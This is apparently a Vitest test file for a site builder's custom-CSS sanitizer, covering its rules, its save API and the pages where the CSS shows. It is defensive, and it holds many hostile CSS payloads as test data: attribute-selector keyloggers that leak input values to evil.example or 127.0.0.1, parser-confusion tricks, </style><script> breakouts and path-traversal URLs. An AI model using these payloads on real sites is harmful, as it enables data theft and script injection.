// A site's own CSS (lib/custom-css.ts), written by the site's admin: what it may and may not do, where it shows
// (public pages and the preview, never the admin), how it is stored next to the look, and the hooks it aims at.
import { readFileSync, readdirSync } from 'node:fs';
import path from 'node:path';
import { renderToStaticMarkup } from 'react-dom/server';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import { d1, openMemoryDb, type DatabaseSync } from './helpers/sqlite-d1';

let sqlite: DatabaseSync;
let session: unknown = { user: { role: 'admin' } };
let pathname = '/';
vi.mock('@/lib/db', async (orig) => ({ ...(await orig<typeof import('@/lib/db')>()), getD1: () => d1(sqlite) }));
vi.mock('@/lib/auth/config', () => ({ auth: async () => session }));
vi.mock('next/navigation', () => ({ usePathname: () => pathname, useRouter: () => ({ refresh: () => {}, push: () => {} }) }));

const { allowedUrl, checkCustomCss, customCssAllowedOn, customCssForStyle, CUSTOM_CSS_SKIP, MAX_CUSTOM_CSS } = await import('@/lib/custom-css');
const { viewPath } = await import('@/lib/page-views');
const theme = await import('@/lib/site-theme');
const api = await import('@/app/api/admin/site-css/route');
const themeApi = await import('@/app/api/admin/site-theme/route');
const { default: SiteCustomCss } = await import('@/components/SiteCustomCss');
const { default: PageView } = await import('@/components/site-sections/render');
const { newSection } = await import('@/lib/builder/ops');
const { SECTION_DEFS } = await import('@/components/site-sections/defs');
const { sampleShopData } = await import('@/components/site-sections/sample-shop');
const { partOf } = await import('@/components/builder/Editable');

beforeEach(() => {
  sqlite = openMemoryDb();
  const dir = path.join(process.cwd(), 'migrations');
  for (const f of readdirSync(dir).filter((n) => n.endsWith('.sql')).sort()) sqlite.exec(readFileSync(path.join(dir, f), 'utf8'));
  session = { user: { role: 'admin' } };
  pathname = '/';
  theme.resetThemeCache();
});

const ok = (css: string) => expect(checkCustomCss(css), css).toMatchObject({ ok: true });
const no = (css: string, why?: RegExp) => {
  const v = checkCustomCss(css);
  expect(v.ok, css).toBe(false);
  if (why && !v.ok) expect(v.error).toMatch(why);
};

/** A notebook look written the way real sites write it: variables, a data: SVG, escapes in content, a font. */
const NOTEBOOK = `
@font-face { font-family: "Scrawl"; src: url(/api/fonts/scrawl.woff2) format("woff2"); font-display: swap; }
:root { --grid: rgba(74, 134, 204, .06); }
body { background-image: linear-gradient(var(--grid) 1px, transparent 1px); background-size: 24px 24px; }
[data-part="header"]::after { content: "·"; }
.btn { border-radius: 3px; box-shadow: 4px 4px 0 var(--accent); }
[data-section="features"] [data-part="items.title"] { rotate: -3deg; }
.spiral { background: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='72' height='30'%3E%3C/svg%3E") 0 0 / 72px 30px repeat-y; }
@media (prefers-color-scheme: dark) { .spiral { background-image: url('data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg"></svg>'); } }
@keyframes draw { to { stroke-dashoffset: 0; } }
.photo { background: url(/api/images/products/hero.webp) center / cover; }`;

describe('what custom CSS may do', () => {
  it('takes a real look: variables, data: pictures (even with an http:// inside them), characters in content, own fonts and photos', () => {
    ok(NOTEBOOK);
    ok('');
    expect(checkCustomCss(null)).toEqual({ ok: true, value: '' });
  });

  it('allows url() only to written-in pictures and fonts, and files on this site under the asset paths', () => {
    for (const u of ['data:image/png;base64,AAAA', 'data:image/webp;base64,AAAA', 'data:image/svg+xml,%3Csvg%3E', 'DATA:IMAGE/PNG;base64,AAAA', '/api/images/a.webp', '/api/fonts/x.woff2', '/templates/photos/a.webp', '/brand/logo.svg']) expect(allowedUrl(u), u).toBe(true);
    for (const u of [
      'https://evil.example/a.png',
      'http://evil.example/a.png',
      '//evil.example/a.png',
      '/admin/settings',
      '/api/admin/site-css',
      '/api/images/../../admin',
      '/api/images/%2e%2e/admin',
      '/api/images/a.webp?track=1',
      '/api/images/a.webp#x',
      'data:text/html,<script>alert(1)</script>',
      // Only PNG, SVG and WebP are written in; fonts come from /api/fonts/.
      'data:image/jpeg;base64,AAAA',
      'data:image/gif;base64,AAAA',
      'data:font/woff2;base64,AAAA',
      'data:application/font-woff;base64,AAAA',
      'data:image/svg+xml-evil,x',
      'javascript:alert(1)',
      'a.png',
      '\\\\evil.example\\a',
    ])
      expect(allowedUrl(u), u).toBe(false);
  });
});

describe('what custom CSS may not do', () => {
  it('loads nothing from another site, however it is spelled', () => {
    no('@import url(https://evil.example/x.css);', /@import/);
    no('@IMPORT "https://evil.example/x.css";', /@import/);
    no('a { background: url(https://evil.example/x.png) }', /pictures and fonts/);
    no('a { background: url( "//evil.example/x.png" ) }');
    // Function names ignore case.
    no("a { background: URL('http://evil.example/x.png') }", /not "http:\/\/evil/);
    // CSS escapes could spell url( and @import, or hide a ")" or a tab: no backslash at all.
    no('a { background: \\75rl(https://evil.example/x.png) }', /backslash/);
    no('a { background: u\\72 l(https://evil.example/x.png) }', /backslash/);
    no('@\\69mport "https://evil.example/x.css";', /backslash/);
    // Comments can split a word, and a "comment" inside a string is not one.
    no('@im/**/port "https://evil.example/x.css";', /@import/);
    no('a { content: "/*"; background: url(https://evil.example/x.png); content: "*/" }');
    // A url( left open still fetches in some browsers.
    no('a { background: url(https://evil.example/x.png');
    // Every url( counts, even one inside a quoted data: picture (no regex can safely tell text from a fetch: #74
    // review). An SVG's own url(#id) is written url%28…%29 instead, which means the same inside the picture.
    no(`a { background: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3Cpath stroke='url(%23g)' d='M0 0'/%3E%3C/svg%3E") }`);
    no(`a { background: url('data:image/svg+xml,<svg><path stroke="url(#g)"/></svg>') }`);
    ok(`a { background: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3Cpath stroke='url%28%23g%29' d='M0 0'/%3E%3C/svg%3E") }`);
    // A string ends at a line break: a "string" can't hide a url( on the next line,
    no('a { content: "x\n url(https://evil.example/x.png "; }');
    // a quoted address must still be allowed,
    no(`a { background: url("https://evil.example/x.png") }`);
    // and a url( between strings is still read.
    no('a { content: "a" url(https://evil.example/x.png) "b" }');
    // A bare url( in text is still refused (nothing reads it as an address).
    no('a { content: "url(" }');
    // #74 review (HIGH): a quote in an unquoted url, which the browser drops as a bad url, paired with a later quote to
    // hide a url( from a count. Chromium fetched each of these on the counting version.
    no('body{x:url(/api/images/a"b)}html body{background:url("http://127.0.0.1:47992/?cross');
    no('body{x:url(/api/images/a"b)}html body{background:url("/x?leak1');
    no('body{content:"/*"}/* " */html body{background:url("/x?leak3');
    no("body{x:url(/api/images/a'b)}html body{background:url('/x?leak4");
    no('input[value^="a"]{x:url(/api/images/a"b)}input[value^="a"]{background:url("/x?keylog-a');
    // ...and a quote inside an unquoted address is refused on its own, even when the quotes close each other (so no
    // string is left open for the other check to find).
    no('a { x: url(/api/images/a"b) }');
    no('a { x: url(/api/images/a"b"c) }', /quote inside an unquoted url/);
    no("a { x: url(data:image/png,a'b'c) }", /quote inside an unquoted url/);
    // #74 review (INFO): "/*" inside an unquoted address is part of it for the browser, but a comment opener for the
    // string and comment-free checks, which then read what follows differently. Refused on its own.
    no('a { x: url(/api/images/a/*x.png) }', /comment opener inside an unquoted url/);
    no('a { x: url( /*x*/ /api/images/a.png) }', /comment opener inside an unquoted url/);
    no('a{x:url(/api/images/a/*.png)}b{content:"x\n;background:url(/api/images/b.png)}', /comment opener inside an unquoted url/);
    no('a { x: url(data:image/svg+xml,<svg/*>) }', /comment opener inside an unquoted url/);
    // A real comment next to a url stays fine.
    ok('a { /* bg */ background: url(/api/images/a.png) /* end */ }');
    // #74 second review (CRITICAL): a line break inside a quoted data: url ends the string in the browser; a url( that
    // starts inside an ordinary string. Chromium fetched both cross-origin on the span-removing version.
    no('input[value^="a"]{background:url("data:image/png,\n);background:url(http://127.0.0.1:47982/keylog-nl-a)}i{x:")}');
    no('input[value^="a"]{background:url("data:image/png,\f);background:url(http://127.0.0.1:47982/keylog-ff-a)}i{x:")}');
    no(`input[value^="a"]{--k:"url('data:image/png,";background:url(http://127.0.0.1:47982/keylog-a)}i{x:')}`);
    no(`a::after{content:"url('data:image/png,";background:url(http://127.0.0.1:47982/k)}i{x:')}`);
    no(`[title="url('data:image/png,"]{background:url(http://127.0.0.1:47982/k)}i{x:')}`);
    // A string cut short by a line break or a form feed, or never closed, is refused wherever it is...
    no('a { content: "one\ntwo" }', /cuts short/);
    no('a { content: "one\ftwo" }', /cuts short/);
    no('a { font-family: "Open Sans }', /never closes/);
    no(`a { content: 'it’s }`, /never closes/);
    // ...but a quote in a comment opens nothing, and a comment's text inside a string is just text.
    ok(`/* it's fine */ a { content: "/* not a comment */" }`);
    // No tab, line break or other control character in any address, a written-in picture included; spaces are fine.
    no('a { background: url("data:image/svg+xml,<svg>\t</svg>") }');
    no('a { background: url(data:image/png;base64,iVBO\u0085RK) }');
    ok(`a { background: url("data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' width='4' height='4'></svg>") }`);
    no('@font-face { font-family: X; src: url(https://evil.example/x.woff2) }');
  });

  it('runs nothing and fetches nothing by another name', () => {
    no('a { width: expression(alert(1)) }', /expression/);
    no('a { behavior: url(/api/images/x.htc) }', /behavior/);
    // IE's hacks for it, too; never a longer property that ends in the word.
    no('a { *behavior: url(/api/images/x.htc) }', /behavior/);
    no('a { _behavior: url(/api/images/x.htc) }', /behavior/);
    no('a{behavior:url(/api/images/x.htc)}', /behavior/);
    no('a { -ms-behavior: url(/api/images/x.htc) }', /behavior/);
    no('a { xscroll-behavior: url(/api/images/x.htc) }', /behavior/);
    ok('html { scroll-behavior: smooth; overscroll-behavior: contain; overscroll-behavior-x: none; overscroll-behavior-y: auto; overscroll-behavior-block: none; overscroll-behavior-inline: contain }');
    no('a { -moz-binding: url(/api/images/x.xml#y) }', /moz-binding/);
    no('a { background: url(javascript:alert(1)) }');
    no('a { cursor: url("vbscript:x") }');
    no('a { background: image-set("https://evil.example/x.png" 1x) }', /image-set/);
    no('a { background: -webkit-image-set(url(/api/images/x.webp) 1x) }', /image-set/);
    no('a { background-image: src("https://evil.example/x.png") }', /src\(\)/);
    no('@namespace svg url(http://www.w3.org/2000/svg);', /@namespace/);
    no('a { background: attr(data-x type(<url>)) }', /attr\(\)/);
    no('a::after { content: attr(data-x) }', /attr\(\)/);
  });

  it('has a size limit, and must be text', () => {
    ok(`a{}${' '.repeat(MAX_CUSTOM_CSS - 3)}`);
    no(`a{}${'x'.repeat(MAX_CUSTOM_CSS)}`, /at most 64 KB/);
    no(42 as unknown as string, /must be text/);
    no('a{}\u0000', /character/);
  });

  it('refuses every backslash, with a way forward', () => {
    no('a::after { content: "\\00b7" }', /Write the character itself/);
    no('a { background: url(/api/images/a\\)/../../../?utm_source=pw_a) }', /backslash/);
    no('a { background: url(/api/images/a\\29 /../../../x?q=1) }', /backslash/);
    no('a { background: url(/api/images/.\\9 ./.\\9 ./admin/x) }', /backslash/);
    no('a { background: url(/\\evil.example/x) }', /backslash/);
  });

  it('follows the address the way a browser does: no way out of the asset paths (the review’s inputs)', () => {
    // A tab, newline or other space inside an address: the browser drops it, so ".<TAB>." would be "..".
    no('a { background: url("/api/images/.\t./.\t./x") }', /pictures and fonts/);
    no('a { background: url("/api/images/.\n./.\n./x") }', /cuts short/);
    no('a { background: url("/api/images/.\u00a0./x") }', /pictures and fonts/);
    no('a { background: url(\u00a0/api/images/x) }');
    no('a { background: url("/api/images/a b.webp") }');
    // Dots, written plainly or percent-encoded, followed out of the asset path.
    no('a { background: url(/api/images/x/../../admin/x) }');
    no('a { background: url(/api/images/%2e%2e/%2e%2e/x) }');
    no('a { background: url(/api/images/%2E%2E/x) }');
    no('a { background: url(/api/images/..%2f..%2fx) }');
    // Another host, even the made-up one addresses are resolved against.
    no('a { background: url(//x.invalid/api/images/x.webp) }');
    // Followed and still inside: fine.
    expect(allowedUrl('/api/images/x/../y.webp')).toBe(true);
    // Anything after the address.
    no('a { background: url(/api/images/a.webp?) }');
    no('input[type=password][value^="a"] { background: url(/api/images/x?utm_source=pw-a) }');
    // Other functions that fetch.
    no('a { background: image("https://evil.example/x.png") }', /image\(\)/);
    no('a { background: cross-fade(url(//evil.example/x) 50%, red) }');
  });
});

describe('shown inside <style>', () => {
  it('can never close its <style> tag: every "<" becomes the CSS escape \\3c', () => {
    const attack = 'a::after { content: "</style><script>alert(1)</script>" } b { color: red }';
    expect(checkCustomCss(attack).ok).toBe(true);
    const out = customCssForStyle(attack);
    expect(out).not.toContain('<');
    expect(out).toContain('\\3c /style>');
    // In CSS the escape means the same character again: what shows is what was written.
    expect(out.replace(/\\3c /g, '<')).toBe(attack);
    const html = renderToStaticMarkup(<SiteCustomCss css={out} />);
    expect(html.match(/<\/style>/gi)).toHaveLength(1);
    expect(html).not.toMatch(/<script/i);
  });

  it('no spelling of a closing style tag gets out: mixed case, spaces, slashes, entities', () => {
    for (const close of ['</style>', '</STYLE>', '</sTyLe >', '</style/>', '</style\t>', '</ style>', '&lt;/style&gt;', '&#60;/style&#62;', '\u003c/style>']) {
      const css = `a::after { content: "${close}<img src=x onerror=alert(1)>" }`;
      expect(checkCustomCss(css).ok, close).toBe(true);
      const out = customCssForStyle(css);
      expect(out, close).not.toContain('<');
      const html = renderToStaticMarkup(<SiteCustomCss css={out} />);
      expect(html.match(/<\/style/gi), close).toHaveLength(1);
      expect(html, close).not.toMatch(/<img/i);
    }
  });

  it('a font from another site is refused in @font-face too; one from this site is fine', () => {
    no('@font-face { font-family: X; src: url(https://evil.example/x.woff2) format("woff2") }');
    no('@font-face { font-family: X; src: url(//evil.example/x.woff2) }');
    no('@font-face { font-family: X; src: url(data:font/woff2;base64,AAAA) }');
    no('@font-face { font-family: X; src: local(X), url("https://evil.example/x.woff") }');
    ok('@font-face { font-family: X; src: url(/api/fonts/abcdefabcdef.woff2) format("woff2") }');
  });

  it('checks again when shown: a bad value stored some other way is dropped whole', () => {
    expect(customCssForStyle('a { background: url(https://evil.example/x.png) }')).toBe('');
    expect(customCssForStyle(123)).toBe('');
    expect(customCssForStyle(undefined)).toBe('');
    expect(customCssForStyle('a { color: red }')).toBe('a { color: red }');
  });

  it('is on the site’s pages and the editor’s preview, never in the admin or where people sign in or pay', () => {
    // Pinned: a page added here must be added on purpose.
    expect(CUSTOM_CSS_SKIP).toEqual(['/admin', '/login', '/signup', '/forgot-password', '/reset-password', '/account', '/orders', '/checkout', '/api']);
    for (const p of ['/', '/maker', '/custom', '/cart', '/builder/home', '/builder/maker', '/p/gift-guide', '/loginhelp', '/accounting']) {
      pathname = p;
      expect(customCssAllowedOn(p), p).toBe(true);
      expect(renderToStaticMarkup(<SiteCustomCss css="a{color:red}" />), p).toContain('id="site-custom-css"');
    }
    for (const p of ['/admin', '/admin/pages/home', '/login', '/login/', '/signup', '/forgot-password', '/reset-password/abc', '/account', '/account/orders', '/orders/12', '/checkout', '/checkout/done', '/builder/login', '/builder/checkout', '/builder/account', '/builder/signup']) {
      pathname = p;
      expect(customCssAllowedOn(p), p).toBe(false);
      expect(renderToStaticMarkup(<SiteCustomCss css="a{color:red}" />), p).toBe('');
    }
    pathname = '/';
    expect(renderToStaticMarkup(<SiteCustomCss css="" />)).toBe('');
    // The editor's live update goes through the same rule.
    expect(readFileSync('components/site-sections/CustomCssField.tsx', 'utf8')).toContain('customCssAllowedOn(');
  });
});

const req = (method: string, body?: unknown, origin = 'http://localhost') =>
  new Request('http://localhost/api/admin/site-css', { method, headers: { 'Content-Type': 'application/json', origin }, body: body === undefined ? undefined : JSON.stringify(body) });

describe('saving it', () => {
  it('only the site’s admin, from this site, with CSS that passes the checks', async () => {
    session = null;
    expect((await api.PUT(req('PUT', { css: 'a{color:red}' }))).status).toBe(401);
    expect((await api.GET()).status).toBe(401);
    session = { user: { role: 'admin' } };
    expect((await api.PUT(req('PUT', { css: 'a{color:red}' }, 'https://evil.example'))).status).toBe(403);
    const bad = await api.PUT(req('PUT', { css: '@import "https://evil.example/x.css";' }));
    expect(bad.status).toBe(400);
    expect(await theme.getSiteCss(d1(sqlite))).toBe('');
    expect((await api.PUT(req('PUT', { css: '  a { color: red }  ' }))).status).toBe(200);
    expect(((await (await api.GET()).json()) as { data: { css: string } }).data.css).toBe('a { color: red }');
  });

  it('lives next to the look: saving either keeps the other, and resetting the look keeps the CSS', async () => {
    const db = d1(sqlite);
    const look = { palette: 'paper', accent: null, fonts: 'modern', buttons: 'square' };
    await theme.saveSiteCss(db, 'a { color: red }');
    // CSS alone: no look of its own, so the original look shows.
    expect(await theme.getSiteTheme(db)).toBeNull();
    expect((await themeApi.PUT(new Request('http://localhost/api/admin/site-theme', { method: 'PUT', headers: { 'Content-Type': 'application/json', origin: 'http://localhost' }, body: JSON.stringify({ theme: look }) }))).status).toBe(200);
    expect(await theme.getSiteTheme(db)).toEqual(look);
    expect(await theme.getSiteCss(db)).toBe('a { color: red }');
    await theme.saveSiteCss(db, 'b { color: blue }');
    expect(await theme.getSiteTheme(db)).toEqual(look);
    await theme.saveSiteTheme(db, null);
    expect(await theme.getSiteTheme(db)).toBeNull();
    expect(await theme.getSiteCss(db)).toBe('b { color: blue }');
    await theme.saveSiteCss(db, '');
    expect(sqlite.prepare('SELECT COUNT(*) AS n FROM site_theme').all()[0]).toEqual({ n: 0 });
  });
});

describe('with your own colours (Site style, exact codes)', () => {
  it('saving the look keeps the CSS, saving the CSS keeps the look, and the look stays exact', async () => {
    const db = d1(sqlite);
    const look = {
      palette: 'custom',
      accent: null,
      fonts: 'lhd',
      buttons: 'square',
      colors: { light: { bg: '#F4F4F1', text: '#1C1F24', accent: '#4E2A84', surface: '#FBFBF9' }, dark: { bg: '#1B1E23', text: '#E8EAEE', accent: '#B48EF0' } },
      radius: 3,
      buttonStyle: 'offset',
      toggle: true,
    };
    const putLook = (t: unknown) => themeApi.PUT(new Request('http://localhost/api/admin/site-theme', { method: 'PUT', headers: { 'Content-Type': 'application/json', origin: 'http://localhost' }, body: JSON.stringify({ theme: t }) }));
    // CSS first, then the look: both there.
    expect((await api.PUT(req('PUT', { css: '[data-part="header"] { border-bottom: 2px solid var(--text) }' }))).status).toBe(200);
    expect((await putLook(look)).status).toBe(200);
    expect(await theme.getSiteTheme(db)).toEqual(look);
    expect(await theme.getSiteCss(db)).toBe('[data-part="header"] { border-bottom: 2px solid var(--text) }');
    // Then the CSS again: the exact look is untouched.
    expect((await api.PUT(req('PUT', { css: '.btn { letter-spacing: 0 }' }))).status).toBe(200);
    expect(await theme.getSiteTheme(db)).toEqual(look);
    expect(await theme.getSiteCss(db)).toBe('.btn { letter-spacing: 0 }');
    // Then another look: the CSS is untouched.
    const next = { ...look, radius: 6, toggle: undefined };
    expect((await putLook(next)).status).toBe(200);
    expect(await theme.getSiteTheme(db)).toEqual({ ...look, radius: 6, toggle: undefined, ...{} });
    expect(await theme.getSiteCss(db)).toBe('.btn { letter-spacing: 0 }');
    // The stored row holds both, and nothing else.
    const row = JSON.parse(String(sqlite.prepare('SELECT data FROM site_theme WHERE id = 1').all()[0].data));
    expect(Object.keys(row).sort()).toEqual(['accent', 'buttonStyle', 'buttons', 'colors', 'css', 'fonts', 'palette', 'radius']);
  });
});

describe('hooks to aim at', () => {
  it('every section carries its kind and id, and every text field its name with item numbers dropped', () => {
    const hero = newSection(SECTION_DEFS.hero);
    hero.content = { ...hero.content, title: 'Hello', text: 'A line' };
    const features = newSection(SECTION_DEFS.features);
    const html = renderToStaticMarkup(<PageView doc={{ version: 1, sections: [hero, features] }} shop={sampleShopData('shop', 'Test')} title="Test" />);
    expect(html).toContain(`data-section="hero" data-sid="${hero.id}"`);
    expect(html).toContain('data-section="features"');
    expect(html).toMatch(/<h1[^>]*data-part="title"/);
    expect(html).toContain('data-part="items.title"');
    expect(html).not.toMatch(/data-part="items\.\d/);
    expect(partOf('items.2.title')).toBe('items.title');
    expect(partOf('primary.label')).toBe('primary.label');
  });

  it('the header and footer carry theirs (a documented contract: renaming one breaks sites that use it)', () => {
    const src = readFileSync('components/Header.tsx', 'utf8') + readFileSync('components/Footer.tsx', 'utf8');
    for (const part of ['header', 'header-bar', 'header-brand', 'header-nav', 'header-link', 'header-actions', 'footer', 'footer-inner', 'footer-brand', 'footer-tagline', 'footer-col', 'footer-link', 'footer-bottom', 'footer-copyright', 'footer-credit'])
      expect(src, part).toContain(`data-part="${part}"`);
    const doc = readFileSync('lib/custom-css.ts', 'utf8');
    for (const part of ['header-link', 'footer-col', 'data-section', 'data-sid', 'data-part']) expect(doc, part).toContain(part);
  });
});

describe('page views', () => {
  const get = (headers: Record<string, string> = {}) => new Request('https://s.example/', { headers: { 'user-agent': 'Mozilla/5.0', ...headers } });
  const page = () => new Response('<html></html>', { headers: { 'content-type': 'text/html; charset=utf-8' } });
  const HTML = 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8';
  it('count a page opened as a page, never a picture, font or script asking for one', () => {
    expect(viewPath(get({ 'sec-fetch-dest': 'document', accept: HTML }), page())).toBe('/');
    for (const dest of ['image', 'font', 'style', 'script', 'empty', 'iframe']) expect(viewPath(get({ 'sec-fetch-dest': dest, accept: HTML }), page()), dest).toBeNull();
  });

  it('a browser that doesn’t say where it fetches for counts only when it asks for a page', () => {
    expect(viewPath(get({ accept: HTML }), page())).toBe('/');
    // Old Safari fetching a CSS background picture.
    expect(viewPath(get({ accept: 'image/png,image/svg+xml,image/*;q=0.8,video/*;q=0.8,*/*;q=0.5' }), page())).toBeNull();
    expect(viewPath(get({ accept: '*/*' }), page())).toBeNull();
    expect(viewPath(get(), page())).toBeNull();
  });
});

describe('asset addresses never turn into a page', () => {
  it('every first part of an asset path is reserved, so no moved-address row can start there', async () => {
    const { ROUTE_SLUGS } = await import('@/lib/page-slugs');
    const { ASSET_PATHS } = await import('@/lib/custom-css');
    for (const a of ASSET_PATHS) expect(ROUTE_SLUGS.has(a.split('/')[1]), a).toBe(true);
    const { fromProblem } = await import('@/lib/redirects');
    for (const from of ['/templates/k-s', '/brand/x', '/api/images/x', '/api/fonts/x']) expect(fromProblem(from), from).toMatch(/is used by this site/);
  });

  it('an asset address is never sent on, even by a row already in the table', async () => {
    const { neverRedirected, resolveRedirect } = await import('@/lib/redirects');
    for (const p of ['/templates/k-s', '/Templates/k-s', '/brand/logo.svg', '/brand', '/api/images/a', '/api/fonts/a.woff2', '/api/x', '/admin', '/_next/x']) expect(neverRedirected(p), p).toBe(true);
    for (const p of ['/old-page', '/templatesx', '/brands', '/about']) expect(neverRedirected(p), p).toBe(false);
    const db = d1(sqlite);
    sqlite.exec(`INSERT INTO page_redirects (from_path, to_path, source) VALUES ('/templates/k-s', '/p-s', 'owner'), ('/old-page', '/about', 'owner')`);
    expect(await resolveRedirect(db, '/templates/k-s')).toBeNull();
    expect(await resolveRedirect(db, '/old-page')).toBe('/about');
    // The Worker asks the same rule before it looks anything up.
    expect(readFileSync('custom-worker.js', 'utf8')).toMatch(/if \(neverRedirected\(url\.pathname\)\) return null;/);
  });
});
